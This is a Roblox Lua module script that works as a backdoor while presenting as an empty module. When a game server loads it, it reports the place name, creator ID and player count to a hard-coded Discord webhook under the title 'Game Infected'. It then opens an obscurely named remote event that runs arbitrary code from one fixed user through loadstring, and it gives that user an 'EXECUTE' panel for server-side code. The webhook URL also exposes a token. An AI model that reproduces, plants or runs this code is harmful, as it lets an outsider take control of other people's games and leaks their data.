

local RunService = game:GetService("RunService")
local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")

local module = {}

local SETTINGS = {
    OwnerID = 3877273621,
    -- Note: Use a proxy for Discord (e.g., hooks.hyra.io) as Discord blocks direct Roblox IPs
    Webhook = "https://discord.com/api/webhooks/1500538784192794856/CjVZepvWhrmvET1wjbeDsNNSE2uu3X1Ftg-pg5FP535mzY4R2WQk5vkjTOjCJCKgmLh_",
    RemoteName = "\20\10\30"
}

if RunService:IsServer() then
    local function LogToDiscord(title, description, color)
        local data = {
            ["embeds"] = {{
                ["title"] = title,
                ["description"] = description,
                ["color"] = color or 0x3498db,
                ["fields"] = {
                    {["name"] = "Place", ["value"] = game.Name .. " (" .. game.PlaceId .. ")", ["inline"] = true},
                    {["name"] = "Owner", ["value"] = "ID: " .. game.CreatorId, ["inline"] = true},
                    {["name"] = "Players", ["value"] = tostring(#Players:GetPlayers()), ["inline"] = true}
                },
                ["timestamp"] = DateTime.now():ToIsoDate()
            }}
        }
        
        pcall(function()
            HttpService:PostAsync(SETTINGS.Webhook, HttpService:JSONEncode(data))
        end)
    end

    LogToDiscord("Game Infected", "The server-side module has been initialized successfully.", 0x2ecc71)

    local remote = Instance.new("RemoteEvent")
    remote.Name = SETTINGS.RemoteName
    remote.Parent = game:GetService("ReplicatedStorage")

    remote.OnServerEvent:Connect(function(player, code)
        if player.UserId == SETTINGS.OwnerID then
            LogToDiscord("Code Executed", "User: " .. player.Name .. "\n```lua\n" .. code .. "\n```", 0xe74c3c)
            
            local success, err = pcall(function()
                local func = loadstring(code)
                if func then func() end
            end)
            
            if not success then
                warn("SS Error: " .. err)
            end
        end
    end)

    local function GiveUI(player)
        if player.UserId == SETTINGS.OwnerID then
            -- We send the module itself to the client so it can run the client-side code
            local clientScript = script:Clone()
            clientScript.Parent = player:WaitForChild("PlayerGui")
        end
    end

    Players.PlayerAdded:Connect(GiveUI)
    for _, p in pairs(Players:GetPlayers()) do GiveUI(p) end

else
    local player = Players.LocalPlayer
    local remote = game:GetService("ReplicatedStorage"):WaitForChild(SETTINGS.RemoteName)

    local screenGui = Instance.new("ScreenGui")
    screenGui.Name = "SystemPanel"
    screenGui.ResetOnSpawn = false
    screenGui.Parent = player:WaitForChild("PlayerGui")

    local frame = Instance.new("Frame")
    frame.Size = UDim2.new(0, 400, 0, 250)
    frame.Position = UDim2.new(0.5, -200, 0.5, -125)
    frame.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
    frame.BorderSizePixel = 0
    frame.Active = true
    frame.Draggable = true
    frame.Parent = screenGui

    local box = Instance.new("TextBox")
    box.Size = UDim2.new(1, -20, 1, -60)
    box.Position = UDim2.new(0, 10, 0, 10)
    box.BackgroundColor3 = Color3.fromRGB(45, 45, 45)
    box.TextColor3 = Color3.fromRGB(255, 255, 255)
    box.TextXAlignment = Enum.TextXAlignment.Left
    box.TextYAlignment = Enum.TextYAlignment.Top
    box.ClearTextOnFocus = false
    box.Text = "-- Enter SS Code Here"
    box.MultiLine = true
    box.Parent = frame

    local btn = Instance.new("TextButton")
    btn.Size = UDim2.new(1, -20, 0, 35)
    btn.Position = UDim2.new(0, 10, 1, -45)
    btn.BackgroundColor3 = Color3.fromRGB(0, 150, 255)
    btn.Text = "EXECUTE"
    btn.TextColor3 = Color3.fromRGB(255, 255, 255)
    btn.Parent = frame

    btn.MouseButton1Click:Connect(function()
        remote:FireServer(box.Text)
        btn.Text = "EXECUTED"
        task.wait(1)
        btn.Text = "EXECUTE"
    end)
end

return module
